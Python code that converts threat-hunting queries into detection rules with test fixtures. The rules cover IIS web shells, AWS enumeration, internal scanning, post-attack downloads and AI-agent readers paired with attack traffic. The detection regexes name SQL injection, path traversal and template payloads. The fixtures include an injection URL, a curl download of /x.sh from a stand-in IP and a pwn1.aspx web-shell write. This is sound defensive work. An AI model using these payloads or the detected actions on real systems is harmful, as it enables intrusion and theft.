    def w3wp_file(s, path, image="C:\\Windows\\System32\\inetsrv\\w3wp.exe"):
        return winx(s, 11, {"Image": image, "TargetFilename": path}, computer="web1", sysmon=True)
    out.append(dict(unit="U40", ref=FSH + "artex/sentinel/hunting/31-antifox-iis-web-shell-then-aws-enumeration.kql:16-45", anchor="| where Services >= 8 and Calls >= 100",
                    rules=[
        own("TD_SIEM_U40_W3WP_CONFIG", "IIS worker process started a shell tool that reads web.config secrets", "HIGH", "T1552.001", {"category": "process_creation"},
            {"shell": [w3wp_child], "config": config_read}, "shell and config", None),
        own("TD_SIEM_U40_W3WP_SHELL", "IIS worker process started a shell or archive tool", "MEDIUM", "T1505.003", {"category": "process_creation"},
            {"shell": [w3wp_child], "config": config_read}, "shell and not config", None),
        own("TD_SIEM_U40_W3WP_WRITE", "IIS worker process wrote an ASPX file or a copied config or log file (pwn, cfg, wc or el names)", "MEDIUM", "T1505.003", fe,
            {"w3wp": [[c("Image", ["re"], r"(?i)(?:^|[\\/])w3wp\.exe$")]],
             "name": [[c("TargetFilename", ["endswith"], ".aspx")], [c("TargetFilename", ["re"], r"(?i)[\\/](pwn[^\\/]*\.aspx|cfg[^\\/]*\.txt|wc[^\\/]*\.txt|el[^\\/]*\.txt)$")]],
             "op": [[c("FileOp", [], "create")]]}, "w3wp and name and op", None),
        own("TD_SIEM_U40_AWS_SERVICES", "AWS List, Get, Describe, HeadObject, CopyObject or DeleteObject calls across eight or more services from one address in 30 minutes", "LOW", "T1580", ct_ls,
            aws_enum, "enum", {"type": "value_count", "group_by": ["sourceIPAddress"], "field": "eventSource", "timespan": "30m", "gte": 8}),
        own("TD_SIEM_U40_AWS_CALLS", "100 or more AWS List, Get, Describe, HeadObject, CopyObject or DeleteObject calls from one address in 30 minutes", "LOW", "T1580", ct_ls,
            aws_enum, "enum", {"type": "event_count", "group_by": ["sourceIPAddress"], "timespan": "30m", "gte": 100}),
        dict(id="TD_SIEM_U40", title="AWS enumeration burst: 100 or more calls across eight or more services from one address in 30 minutes (AntiFox)",
             sev="MEDIUM", attack="T1580",
             corr={"type": "temporal", "rules": ["TD_SIEM_U40_AWS_SERVICES", "TD_SIEM_U40_AWS_CALLS"], "group_by": ["sourceIPAddress"], "timespan": "30m"})],
        fixtures=[(["TD_SIEM_U40", "TD_SIEM_U40_AWS_SERVICES", "TD_SIEM_U40_AWS_CALLS", "TD_SIEM_U40_W3WP_CONFIG"], [w3wp(0, ps, cfg)] + burst(100, enum, start=3600, step=10)),
                  (["TD_SIEM_U40_AWS_CALLS", "TD_SIEM_U40_W3WP_SHELL"],
                   [w3wp(0, "C:\\Windows\\System32\\whoami.exe", "whoami /priv")] + burst(100, lambda i, s: enum(i, s, nsvc=7), start=3600, step=10)),
                  (["TD_SIEM_U40_AWS_SERVICES", "TD_SIEM_U40_W3WP_WRITE"],
                   [w3wp_file(0, "C:\\inetpub\\wwwroot\\upload\\pwn1.aspx")] + burst(99, enum, start=3600, step=10)),
                  ([], [w3wp_file(0, "C:\\inetpub\\wwwroot\\upload\\notes.txt"), w3wp(1, "C:\\Windows\\System32\\notepad.exe", "notepad")]),
                  (["TD_SIEM_U40_AWS_SERVICES"], burst(100, enum, start=3600, step=30))]))  # 100 calls over 50 minutes

    # U42: ARTEX noise-profile scanner flags and bbot output runs (hunt 28), and the
    # console sign-in or a session token in a URL on port 8787 (hunt 29).
    noise = r"--max-rate 2 --max-retries 2|-rate-limit 2 -c 1|-rl 2 -[tc] 1|-rate 2 -t 1|--rate-limit 2 --workers 1|--delay=0\.(5|2|05)\b"
    def tool(s, image, line):
        return winx(s, 1, {"Image": image, "CommandLine": line, "ParentImage": "/bin/bash"}, computer="web1", sysmon=True)
    def proxied(s, url, ip="10.0.0.9"):
        return {"fmt": "squid", "file": "access.log", "line": f"{SIEM_T0 + s:.3f}    120 {ip} TCP_MISS/200 512 GET {url} - HIER_DIRECT/203.0.113.30 application/json"}
    out.append(dict(unit="U42", ref=FSH + "artex/sentinel/hunting/28-artex-running-on-a-monitored-host.kql:33-41", anchor=noise, rules=[
        own("TD_SIEM_U42_NOISE", "Scanner run with ARTEX's noise-profile rate flags, or a bbot run writing bbot-output", "MEDIUM", "T1588.002",
            {"category": "process_creation"},
            {"flags": [[c("CommandLine", ["re"], noise), c("Image", ["re"], r"(?i)(?:^|[\\/])(?:nmap|nuclei|httpx|katana|ffuf|dalfox|python3|sqlmap)$")]],
             "bbot": [[c("CommandLine", ["re"], r"-o bbot-output")]]}, "flags or bbot", None),
        own("TD_SIEM_U42_CONSOLE", "ARTEX console sign-in or session token in a URL on port 8787", "MEDIUM", "T1071.001", {"category": "proxy"},
            {"port": [[c("c-uri", ["contains"], ":8787/")]],
             "signin": [[c("c-uri", ["re"], r"(?i)/api/(?:auth/status|auth/login|ready)(?:[^a-z0-9]|$)")]],
             "token": [[c("c-uri", ["contains", "cased"], "token=ey")]]}, "port and (signin or token)", None,
            refs=[FSH + "artex/sentinel/hunting/29-artex-console-traffic-in-proxy-logs.kql:23-30"],
            desc="Only the URL form is read (a proxy log names no destination port otherwise).")],
        fixtures=[(["TD_SIEM_U42_NOISE"], [tool(0, "/usr/bin/nuclei", "nuclei -u https://shop.example -rl 2 -c 1")]),
                  (["TD_SIEM_U42_NOISE"], [tool(0, "/usr/bin/python3", "bbot -t example.com -o bbot-output")]),
                  ([], [tool(0, "/usr/bin/nuclei", "nuclei -u https://shop.example -rl 20 -c 10")]),
                  (["TD_SIEM_U42_CONSOLE"], [proxied(0, "http://203.0.113.40:8787/api/auth/status")]),
                  ([], [proxied(0, "http://203.0.113.40:8080/api/auth/status")])]))
    # SURI 3801080 and 3801081: an inside host scanning, read from EVE flow records
    # (the signatures count packets with given TCP flags under a threshold).
    suri_ls = {"product": "suricata", "category": "network"}
    home = c("src_ip", ["cidr", "expand"], *HOME)
    def flow(i, s, ts="02", tc="14", src="10.0.0.9", dst="10.0.0.20", port=None, syn=True):
        return ev(s, "flow", src_ip=src, dest_ip=dst, dest_port=port if port is not None else 1000 + i, src_port=40000 + i,
                  flow={"pkts_toserver": 1, "pkts_toclient": 1, "bytes_toserver": 60, "bytes_toclient": 54, "state": "closed", "reason": "timeout"},
                  tcp={"tcp_flags": "16", "tcp_flags_ts": ts, "tcp_flags_tc": tc, "syn": syn, "rst": tc == "14", "state": "closed"})
    rates = "behaviors/suricata/rates-and-sequences.rules"
    out.append(dict(unit="SURI-behaviors-3801080-18", ref=rates + ":20", anchor="sid:3801080;", rules=[
        own("TD_SURI_3801080_NATIVE", "TD Scan from an inside host, 50 refused connections in 10 seconds", "LOW", "T1046", suri_ls,
            {"refused": [[c("event_type", ["cased"], "flow"), c("proto", ["cased"], "TCP"), c("tcp.tcp_flags_ts", [], "02"), c("tcp.tcp_flags_tc", [], "14"), home]]},
            "refused", {"type": "event_count", "group_by": ["src_ip"], "timespan": "10s", "gte": 50},
            desc="Read from Suricata EVE flow records: a flow whose client sent only a SYN and whose server answered only RST and ACK is one refused connection, "
                 "counted per inside client as the signature's threshold (track by_dst on the RST-ACK) does.")],
        fixtures=[(["TD_SURI_3801080_NATIVE"], burst(50, flow, step=0.1)),
                  ([], burst(49, flow, step=0.1) + [flow(49, 5, tc="12")]),  # the last one was accepted (SYN-ACK)
                  ([], burst(50, lambda i, s: flow(i, s, src="203.0.113.9"), step=0.1))]))
    odd = r"^(?:[1-9]\d{0,2}|10[01]\d|102[0-3])$"
    usual = ["21", "22", "25", "43", "53", "80", "110", "119", "143", "443", "465", "563", "587", "853", "873", "989", "990", "993", "995"]
    out.append(dict(unit="SURI-behaviors-3801081-19", ref=rates + ":23", anchor="sid:3801081;", rules=[
        own("TD_SURI_3801081_NATIVE", "TD Scan from an inside host, 30 new connections in a minute to outside ports ordinary clients do not use", "LOW", "T1046", suri_ls,
            {"syn": [[c("event_type", ["cased"], "flow"), c("proto", ["cased"], "TCP"), c("tcp.syn", [], "true"), home, c("dest_port", ["re"], odd)]],
             "inside_dst": [[c("dest_ip", ["cidr", "expand"], *HOME)]], "usual": [[c("dest_port", ["num"], *usual)]]},
            "syn and not inside_dst and not usual", {"type": "event_count", "group_by": ["src_ip"], "timespan": "60s", "gte": 30},
            desc="Read from Suricata EVE flow records: each TCP flow the inside host opened with a SYN is one new connection (Suricata counts SYN packets, so retransmits count there and not here).")],
        fixtures=[(["TD_SURI_3801081_NATIVE"], burst(30, lambda i, s: flow(i, s, tc="14", dst="203.0.113.20", port=200 + i), step=1)),
                  ([], burst(29, lambda i, s: flow(i, s, tc="14", dst="203.0.113.20", port=200 + i), step=1) + [flow(29, 30, dst="203.0.113.20", port=443)]),
                  ([], burst(30, lambda i, s: flow(i, s, tc="14", dst="10.0.5.20", port=200 + i), step=1))]))

    # SURI 3801135: a web server that received a web attack downloads from a bare
    # address with a command-line tool within two minutes. The URL and header
    # markers (the signatures that set td.web.attacked) and the download signature
    # are converted by native_rule without their xbits, and joined in order on
    # the server address (marker dest_ip, download src_ip).
    marks, mark_conds, skipped, mark_parts = {}, [], [], []
    for sid, head, o in suri_lines(td, rates):
        if not any(k == "xbits" and v.startswith("set,td.web.attacked") for k, v in o):
            continue
        try:
            nr, _ = native_rule(head, [(k, v) for k, v in o if k not in ("xbits", "noalert", "flowbits")], sid, {"id": "TD_SURI_" + sid}, {})
        except Unsupported as e:
            skipped.append(f"{sid} ({e})")
            continue
        s = nr["match"]["selections"]
        marks.update({f"m{sid}_{k}": v for k, v in s.items()})
        mark_conds.append("(" + re.sub(r"\b(match|not_\d+)\b", lambda m: f"m{sid}_{m.group(1)}", nr["match"]["condition"]) + ")")
        mark_parts.append(s)
    # Every marker reads "match and not not_1" with the same exclusion (the
    # sender is not --home-net): one OR of the matches and one exclusion keep
    # the selection count low, so a match allocates no map on the heap.
    if all(set(s) == {"match", "not_1"} and s["not_1"] == mark_parts[0]["not_1"] for s in mark_parts):
        marks = {"match": [alt for s in mark_parts for alt in s["match"]], "not_1": mark_parts[0]["not_1"]}
        mark_conds = ["(match and not not_1)"]
    dl = next(((h, o) for sid, h, o in suri_lines(td, rates) if sid == "3801135"), None)
    if dl is None:
        sys.exit(f"{rates}: sid 3801135 is gone; re-port it")
    dnr, _ = native_rule(dl[0], [(k, v) for k, v in dl[1] if k != "xbits"], "3801135", {"id": "TD_SURI_3801135"}, {})
    def ehttp(s, src, dst, url, ua="Mozilla/5.0", host="shop.example"):
        return ev(s, "http", src_ip=src, dest_ip=dst, dest_port=80, http={"hostname": host, "url": url, "http_method": "GET", "status": 200, "http_user_agent": ua})
    attack = ehttp(0, "203.0.113.9", "10.0.0.5", "/item.php?id=1%27%20union%20select%20password%20from%20users--")
    fetch = lambda s, src="10.0.0.5": ehttp(s, src, "203.0.113.66", "/x.sh", ua="curl/8.5.0", host="203.0.113.66")
    out.append(dict(unit="SURI-behaviors-3801135-21", ref=rates + ":32-45,54", anchor="sid:3801135;", rules=[
        own("TD_SIEM_SURI_3801135_MARK", "Web attack marker in a request to an inside web server (URL or header)", "LOW", "T1190", suri_ls, marks, " or ".join(mark_conds), None,
            desc="The markers of rates-and-sequences.rules without their xbits; the ones native_rule cannot convert are left out: " + ", ".join(skipped) + "."),
        own("TD_SIEM_SURI_3801135_DOWNLOAD", "Inside web server fetched over HTTP from a bare address with a command-line tool", "LOW", "T1105", suri_ls,
            dnr["match"]["selections"], dnr["match"]["condition"], None, desc="sid 3801135 without its xbits condition."),
        dict(id="TD_SURI_3801135_NATIVE", title="TD Web server downloaded from a bare address with a command-line tool within two minutes of a web attack",
             sev="MEDIUM", attack="T1105",
             corr={"type": "temporal_ordered", "rules": ["TD_SIEM_SURI_3801135_MARK", "TD_SIEM_SURI_3801135_DOWNLOAD"], "group_by": ["server"],
                   "aliases": {"server": {"TD_SIEM_SURI_3801135_MARK": "dest_ip", "TD_SIEM_SURI_3801135_DOWNLOAD": "src_ip"}}, "timespan": "120s"})],
        fixtures=[(["TD_SURI_3801135_NATIVE", "TD_SIEM_SURI_3801135_MARK", "TD_SIEM_SURI_3801135_DOWNLOAD"], [attack, fetch(30)]),
                  (["TD_SIEM_SURI_3801135_MARK", "TD_SIEM_SURI_3801135_DOWNLOAD"], [attack, fetch(30, src="10.0.0.6")]),  # another server
                  (["TD_SIEM_SURI_3801135_MARK", "TD_SIEM_SURI_3801135_DOWNLOAD"], [attack, fetch(150)]),  # after two minutes
                  (["TD_SIEM_SURI_3801135_MARK", "TD_SIEM_SURI_3801135_DOWNLOAD"], [fetch(0), ehttp(30, "203.0.113.9", "10.0.0.5", attack["line"]["http"]["url"])]),  # wrong order
                  ([], [ehttp(0, "203.0.113.9", "10.0.0.5", "/item.php?id=1"),
                        ehttp(30, "10.0.0.5", "203.0.113.66", "/x.sh", ua="curl/8.5.0", host="downloads.example.org")])]))

    # Units that need referenced rules which report only through their
    # correlation (Sigma's generate, default off).
    web_ls = {"category": "webserver"}
    quiet = "One step of a correlation; it reports only through it."

    # U03: an AI agent's page reader and attack tooling or payloads from the same
    # source (upstream joins Readers and attack traffic on Src and Host, no order).
    reader_ua = r"(Claude-User \(claude-code/|^QwenCode/|^KimiCLI/|^opencode/)"
    payload = r"(?i)(union(\s|\+|%20)+select|sleep\(|\.\./|%2e%2e|/etc/passwd|<script|%3cscript|\$\{|\{\{|/\.git/|/\.env)"
    reader_cl = "Claude-User (claude-code/2.0.14; +https://support.anthropic.com/)"
    out.append(dict(unit="U03", ref=BSH + "03-ai-agent-page-reader-next-to-attack-traffic.kql:15-33", anchor="| join kind=inner Readers on Src, Host", rules=[
        own("TD_SIEM_U03_READER", "Web request with an AI agent page reader user agent", "INFO", "T1594", web_ls,
            {"reader": [[c("cs-user-agent", ["re"], reader_ua)]]}, "reader", None, desc=quiet),
        own("TD_SIEM_U03_ATTACK", "Web request from attack tooling or with an attack payload", "INFO", "T1595.002", web_ls,
            {"reader": [[c("cs-user-agent", ["re"], reader_ua)]],
             "tool": [[c("cs-user-agent", ["startswith"], "curl/", "python-requests/", "Python-urllib/")],
                      [c("cs-user-agent", ["contains"], "sqlmap", "Nuclei", "nuclei", "Fuzz Faster U Fool", "Nikto", "dirsearch", "WPScan", "katana", "dalfox", "HeadlessChrome")]],
             "payload": [[c("cs-uri", ["re"], payload)]]}, "(tool or payload) and not reader", None, desc=quiet),
        dict(id="TD_SIEM_U03", title="AI agent page reader and attack traffic from the same source", sev="HIGH", attack="T1190",
             desc="Upstream joins on source and host over 14 days with no order; grouped by client address only (a combined access log names no site).",
             corr={"type": "temporal", "rules": ["TD_SIEM_U03_READER", "TD_SIEM_U03_ATTACK"], "group_by": ["c-ip"], "timespan": "14d"})],
        fixtures=[(["TD_SIEM_U03", "TD_SIEM_U03_READER", "TD_SIEM_U03_ATTACK"],
                   [web(0, "203.0.113.7", "/docs/api", ua=reader_cl), web(600, "203.0.113.7", "/item?id=1%20union%20select%201", ua="Mozilla/5.0")]),
                  (["TD_SIEM_U03", "TD_SIEM_U03_READER", "TD_SIEM_U03_ATTACK"],  # attack first: no order
                   [web(0, "203.0.113.7", "/", ua="sqlmap/1.8"), web(60, "203.0.113.7", "/docs", ua="QwenCode/0.0.9 (linux; x64)")]),
                  (["TD_SIEM_U03_READER", "TD_SIEM_U03_ATTACK"], [web(0, "203.0.113.7", "/docs/api", ua=reader_cl), web(60, "203.0.113.8", "/", ua="curl/8.5.0")]),
                  (["TD_SIEM_U03_READER", "TD_SIEM_U03_ATTACK"], [web(0, "203.0.113.7", "/docs/api", ua=reader_cl), web(15 * 86400, "203.0.113.7", "/", ua="curl/8.5.0")]),
                  (["TD_SIEM_U03_READER"], [web(0, "203.0.113.7", "/../etc/passwd", ua=reader_cl)]),  # a payload sent by the reader itself is not attack traffic
                  ([], [web(0, "203.0.113.7", "/index.html")])]))

    # ZEEK-B-READER-ATTACK: a page read with an agent reader, then, within an hour,
    # tool traffic or a payload URI from the same source to the same host.
    tool_uas = r"^curl/|^python-requests/|^Python-urllib/|sqlmap|[Nn]uclei|Fuzz Faster U Fool|Nikto|dirsearch|WPScan|katana|dalfox|HeadlessChrome"
    payload_uri = (r"(?i:union(\s|\+|%20)+select)|(?i:sleep\()|(?i:extractvalue)|\.\./|(?i:%2e%2e)|/etc/passwd|(?i:<script|%3cscript)|\$\{|\{\{|/\.git/|/\.env"
                   r"|(?i:wp-config)|(?i:phpinfo)")
    zreader = r"Claude-User \(claude-code/|^QwenCode/|^KimiCLI/|^opencode/"
    def zhttp(s, ua, uri="/docs", src="203.0.113.10", host="shop.test"):
        return zk("http", s, id__orig_h=src, id__resp_h="10.0.0.5", id__resp_p=80, method="GET", host=host, uri=uri, status_code=200, user_agent=ua)
    out.append(dict(unit="ZEEK-B-READER-ATTACK", ref=ZB + "page-reader-with-attack-traffic.zeek:29-33,54-76", anchor="const page_reader_window: interval = 1hr", rules=[
        own("TD_ZEEK_B_READER_ATTACK_READ", "Page read with an AI agent reader user agent (Zeek http.log)", "INFO", "T1594", zeek_ls,
            {"reader": [[c("user_agent", ["re"], zreader)]]}, "reader", None, desc=quiet, refs=[ZB + "main.zeek:34-46"]),
        own("TD_ZEEK_B_READER_ATTACK_TOOL", "Attack tool user agent or payload URI (Zeek http.log)", "INFO", "T1190", zeek_ls,
            {"reader": [[c("user_agent", ["re"], zreader)]], "tool": [[c("user_agent", ["re"], tool_uas)], [c("uri", ["re"], payload_uri)]]},
            "tool and not reader", None, desc=quiet),
        dict(id="TD_ZEEK_B_READER_ATTACK", title="AI agent page reads, then attack traffic from the same source to the same host within an hour",
             sev="HIGH", attack="T1190", desc="Zeek keys the host by the Host header, lowercased; this port groups by the host as logged.",
             corr={"type": "temporal_ordered", "rules": ["TD_ZEEK_B_READER_ATTACK_READ", "TD_ZEEK_B_READER_ATTACK_TOOL"],
                   "group_by": ["id.orig_h", "host"], "timespan": "1h"})],
        fixtures=[(["TD_ZEEK_B_READER_ATTACK", "TD_ZEEK_B_READER_ATTACK_READ", "TD_ZEEK_B_READER_ATTACK_TOOL"],
                   [zhttp(0, "KimiCLI/0.40"), zhttp(600, "Mozilla/5.0", uri="/view?f=../../etc/passwd")]),
                  (["TD_ZEEK_B_READER_ATTACK_READ", "TD_ZEEK_B_READER_ATTACK_TOOL"], [zhttp(0, "curl/8.5.0"), zhttp(600, "KimiCLI/0.40")]),  # tool first
                  (["TD_ZEEK_B_READER_ATTACK_READ", "TD_ZEEK_B_READER_ATTACK_TOOL"], [zhttp(0, "KimiCLI/0.40"), zhttp(600, "curl/8.5.0", host="other.test")]),
                  (["TD_ZEEK_B_READER_ATTACK_READ", "TD_ZEEK_B_READER_ATTACK_TOOL"], [zhttp(0, "KimiCLI/0.40"), zhttp(3700, "curl/8.5.0")]),
                  ([], [zhttp(0, "Mozilla/5.0")])]))

    # U04: one public source shows three or more user agent families and twenty or
    # more requests in a minute. The families are upstream's case(), in order.
    fam = [("AWS", [[c("cs-user-agent", ["startswith"], "Boto3", "aws-cli", "aws-sdk")]]),
           ("PYTHON", [[c("cs-user-agent", ["contains"], "python-requests", "Python-urllib", "aiohttp", "httpx")]]),
           ("CURL", [[c("cs-user-agent", ["startswith"], "curl/")]]),
           ("NORMA", [[c("cs-user-agent", ["startswith"], "norma")]]),
           ("GO", [[c("cs-user-agent", ["startswith"], "Go-http-client")]]),
           ("SCANNER", [[c("cs-user-agent", ["contains"], "nuclei", "sqlmap", "ffuf", "katana", "gobuster", "nikto")]]),
           ("BROWSER", [[c("cs-user-agent", ["startswith"], "Mozilla/5.0")]]),
           ("OTHER", None)]
    pub = {"src": [[c("c-ip", ["re"], ".")]], "private": [[c("c-ip", ["cidr"], *PRIVATE4, "100.64.0.0/10", "127.0.0.1")]]}
    u04 = []
    for n, (name, sel) in enumerate(fam):
        # The earlier families as one OR selection: few selection names keep
        # the match free of heap allocations (TestMatchRecordDoesNotAllocate).
        sels = dict(pub)
        earlier = ""
        if n:
            sels["earlier"] = [alt for k in range(n) for alt in fam[k][1]]
            earlier = " and not earlier"
        if sel:
            sels["family"] = sel
        u04.append(own(f"TD_SIEM_U04_{name}", f"Web request from the {name.lower()} user agent family", "INFO", "T1595.002", web_ls, sels,
                       ("src and family" if sel else "src") + " and not private" + earlier, None, desc=quiet))
    fams = [r["id"] for r in u04]
    u04 += [dict(id="TD_SIEM_U04_FAMILIES", title="Three or more user agent families from one source in a minute", sev="LOW", attack="T1595.002",
                 corr={"type": "value_count", "rules": fams, "group_by": ["c-ip"], "field": "_rule", "timespan": "1m", "gte": 3}),
            dict(id="TD_SIEM_U04_REQUESTS", title="Twenty or more requests from one source in a minute", sev="INFO", attack="T1595.002",
                 corr={"type": "event_count", "rules": fams, "group_by": ["c-ip"], "timespan": "1m", "gte": 20}),
            dict(id="TD_SIEM_U04", title="User agent family burst: three or more families and twenty or more requests from one source in a minute",
                 sev="MEDIUM", attack="T1595.002", desc="Grouped by client address; upstream bins by minute.",
                 corr={"type": "temporal", "rules": ["TD_SIEM_U04_FAMILIES", "TD_SIEM_U04_REQUESTS"], "group_by": ["c-ip"], "timespan": "1m"})]
    mix = ["Boto3/1.40.0", "python-requests/2.32.3", "curl/8.5.0", "Mozilla/5.0 (X11)"]
    out.append(dict(unit="U04", ref=BSH + "04-user-agent-family-burst-from-one-source.kql:10-28", anchor="| where Families >= 3 and Requests >= 20", rules=u04,
                    fixtures=[(["TD_SIEM_U04", "TD_SIEM_U04_FAMILIES", "TD_SIEM_U04_REQUESTS", "TD_SIEM_U04_AWS", "TD_SIEM_U04_PYTHON", "TD_SIEM_U04_CURL", "TD_SIEM_U04_BROWSER"],
                               burst(20, lambda i, s: web(s, "203.0.113.7", f"/p{i}", ua=mix[i % 4]), step=2)),
                              (["TD_SIEM_U04_FAMILIES", "TD_SIEM_U04_NORMA", "TD_SIEM_U04_GO", "TD_SIEM_U04_SCANNER", "TD_SIEM_U04_OTHER"],
                               [web(i * 5, "203.0.113.7", "/", ua=u) for i, u in enumerate(["norma/0.4", "Go-http-client/1.1", "nuclei - open-source", "Wget/1.21"])]),
                              (["TD_SIEM_U04_REQUESTS", "TD_SIEM_U04_AWS", "TD_SIEM_U04_PYTHON"],
                               burst(20, lambda i, s: web(s, "203.0.113.7", f"/p{i}", ua=mix[i % 2]), step=2)),  # two families
                              (["TD_SIEM_U04_FAMILIES", "TD_SIEM_U04_AWS", "TD_SIEM_U04_PYTHON", "TD_SIEM_U04_CURL", "TD_SIEM_U04_BROWSER"],
                               burst(20, lambda i, s: web(s, "203.0.113.7", f"/p{i}", ua=mix[i % 4]), step=4)),  # 20 requests over 76 seconds
                              ([], burst(20, lambda i, s: web(s, "10.0.0.7", f"/p{i}", ua=mix[i % 4]), step=2))]))  # a private source

    # U07: a blob written and deleted by the same caller within two seconds.
    st_ls = {"product": "azure", "service": "storage"}
    def blob(s, op, key="/acct1/data/probe-01.txt", ip="203.0.113.20:51734", status=None):
        cat = "StorageDelete" if op == "DeleteBlob" else "StorageWrite"
        return az(s, cat, resourceId="/subscriptions/s/resourceGroups/rg/providers/Microsoft.Storage/storageAccounts/acct1/blobServices/default",
                  operationName=op, statusCode=status or (202 if op == "DeleteBlob" else 201), callerIpAddress=ip,
                  properties={"accountName": "acct1", "objectKey": key, "userAgentHeader": "python-requests/2.32.3"})
    bkey = ["properties.objectKey", "callerIpAddress"]
    out.append(dict(unit="U07", ref=BSH + "07-azure-capability-checks-validate-sweeps-and-kudu-sign-ins.kql:10-22", anchor="where DeleteTime between (WriteTime .. WriteTime + 2s)",
                    rules=[
        own("TD_SIEM_U07_WRITE", "Blob written (PutBlob or PutBlockList, 200 or 201)", "INFO", "T1526", st_ls,
            {"w": [[c("operationName", ["cased"], "PutBlob", "PutBlockList"), c("statusCode", ["num"], "200", "201")]]}, "w", None, desc=quiet),
        own("TD_SIEM_U07_DELETE", "Blob deleted (DeleteBlob, 200 or 202)", "INFO", "T1526", st_ls,
            {"d": [[c("operationName", ["cased"], "DeleteBlob"), c("statusCode", ["num"], "200", "202")]]}, "d", None, desc=quiet),
        dict(id="TD_SIEM_U07", title="Blob written and deleted again by the same caller within two seconds (write permission test)", sev="MEDIUM", attack="T1526",
             desc="Joined on the object key (it starts with the account name) and the caller address, as upstream. The delete must be strictly later than the write.",
             corr={"type": "temporal_ordered", "rules": ["TD_SIEM_U07_WRITE", "TD_SIEM_U07_DELETE"], "group_by": bkey, "timespan": "2s"})],
        fixtures=[(["TD_SIEM_U07", "TD_SIEM_U07_WRITE", "TD_SIEM_U07_DELETE"], [blob(0, "PutBlob"), blob(1.2, "DeleteBlob")]),
                  (["TD_SIEM_U07_WRITE", "TD_SIEM_U07_DELETE"], [blob(0, "PutBlob"), blob(3, "DeleteBlob")]),
                  (["TD_SIEM_U07_WRITE", "TD_SIEM_U07_DELETE"], [blob(0, "PutBlob"), blob(1, "DeleteBlob", ip="198.51.100.9:40000")]),
                  ([], [blob(0, "PutBlob", status=403), blob(1, "DeleteBlob", status=404)])]))

    # U11: a decrypted parameter read, then an SSM SendCommand by the same identity
    # within a minute, both from an outside address and not an AWS service.
    ext = {"public": [[c("sourceIPAddress", ["re"], PUBLIC_IP4)]], "private": priv, "svc": [[c("userIdentity.type", ["cased"], "AWSService")]]}
    arn11 = "arn:aws:sts::111122223333:assumed-role/ops/i-0a1b2c3d4e5f60718"
    def ssm(s, name, ip="203.0.113.9", arn=arn11, dec=True):
        return ct(s, name, ip=ip, arn=arn, typ="AssumedRole", source="ssm.amazonaws.com",
                  params={"name": "/prod/db/password", "withDecryption": dec} if name == "GetParameter" else {"documentName": "AWS-RunShellScript"})
    out.append(dict(unit="U11", ref=BSH + "08-aws-credentials-used-at-machine-speed.kql:17-21,50-57", anchor="where SendTime between (DecryptTime .. (DecryptTime + 1m))",
                    rules=[
        own("TD_SIEM_U11_DECRYPT", "Parameter read with decryption from an outside address", "INFO", "T1555.006", ct_ls,
            dict(ext, call=[[c("eventName", ["cased"], "GetParameter"), c("requestParameters.withDecryption", [], "true")]]),
            "call and public and not private and not svc", None, desc=quiet),
        own("TD_SIEM_U11_SEND", "SSM SendCommand from an outside address", "INFO", "T1651", ct_ls,
            dict(ext, call=[[c("eventName", ["cased"], "SendCommand")]]), "call and public and not private and not svc", None, desc=quiet),
        dict(id="TD_SIEM_U11", title="Decrypted parameter read, then SSM SendCommand by the same identity within a minute", sev="HIGH", attack="T1651",
             corr={"type": "temporal_ordered", "rules": ["TD_SIEM_U11_DECRYPT", "TD_SIEM_U11_SEND"], "group_by": ["userIdentity.arn"], "timespan": "1m"})],
        fixtures=[(["TD_SIEM_U11", "TD_SIEM_U11_DECRYPT", "TD_SIEM_U11_SEND"], [ssm(0, "GetParameter"), ssm(29, "SendCommand")]),
                  (["TD_SIEM_U11_DECRYPT", "TD_SIEM_U11_SEND"], [ssm(0, "GetParameter"), ssm(90, "SendCommand")]),
                  (["TD_SIEM_U11_DECRYPT", "TD_SIEM_U11_SEND"], [ssm(0, "GetParameter"), ssm(29, "SendCommand", arn="arn:aws:iam::111122223333:user/ops")]),
                  (["TD_SIEM_U11_DECRYPT", "TD_SIEM_U11_SEND"], [ssm(29, "GetParameter"), ssm(0, "SendCommand")]),
                  ([], [ssm(0, "GetParameter", dec=False), ssm(29, "SendCommand", ip="10.0.0.9")])]))

    # U17: a server connects out to an address that was sending it web requests,
    # within a day after the requests (upstream: FirstProbe .. LastProbe + 1d).
    def outconn(s, dst, port="28001"):
        return winx(s, 3, {"Image": "C:\\Windows\\System32\\cmd.exe", "Protocol": "tcp", "Initiated": "true", "SourceIp": "10.0.0.5",
                           "DestinationIp": dst, "DestinationPort": port}, computer="web1", sysmon=True)
    out.append(dict(unit="U17", ref=GSH + "04-server-calls-back-to-the-address-that-probed-it.kql:12-28", anchor="| where Timestamp between (FirstProbe .. (LastProbe + Lookback))",
                    rules=[
        own("TD_SIEM_U17_PROBE", "Web request from an outside address", "INFO", "T1190", web_ls,
            {"src": [[c("c-ip", ["re"], ".")]], "private": [[c("c-ip", ["cidr"], *PRIVATE4)]]}, "src and not private", None, desc=quiet),
        own("TD_SIEM_U17_CONNECT", "Host connection to a public address", "INFO", "T1071", {"product": "windows", "category": "network_connection"},
            {"out": [[c("Initiated", [], "true"), c("DestinationIp", ["re"], ".")]],
             "local": [[c("DestinationIp", ["cidr"], *PRIVATE4, "127.0.0.0/8", "169.254.0.0/16", "100.64.0.0/10", "::1/128", "fe80::/10", "fc00::/7")]]},
            "out and not local", None, desc=quiet),
        dict(id="TD_SIEM_U17", title="Server connected out to an address that had been sending it requests", sev="HIGH", attack="T1071",
             desc="Within 25 hours after the latest request from that address (upstream: during the requests or a day after). Host connection records "
                  "come from Windows Sysmon; PentAGI's worker ports 28000-29999 are in the matched connection's DestinationPort.",
             corr={"type": "temporal_ordered", "rules": ["TD_SIEM_U17_PROBE", "TD_SIEM_U17_CONNECT"], "group_by": ["prober"],
                   "aliases": {"prober": {"TD_SIEM_U17_PROBE": "c-ip", "TD_SIEM_U17_CONNECT": "DestinationIp"}}, "timespan": "25h"})],
        fixtures=[(["TD_SIEM_U17", "TD_SIEM_U17_PROBE", "TD_SIEM_U17_CONNECT"], [web(0, "203.0.113.66", "/upload.php"), outconn(3600, "203.0.113.66")]),
                  (["TD_SIEM_U17_PROBE", "TD_SIEM_U17_CONNECT"], [web(0, "203.0.113.66", "/upload.php"), outconn(3600, "203.0.113.67")]),
                  (["TD_SIEM_U17_PROBE", "TD_SIEM_U17_CONNECT"], [web(0, "203.0.113.66", "/upload.php"), outconn(26 * 3600, "203.0.113.66")]),
                  ([], [web(0, "10.0.0.66", "/upload.php"), outconn(3600, "10.0.0.66")])]))

    # ZEEK-B-CALLBACK: three or more payload requests from an outside address to a
    # server, then the server connects to that address within an hour.
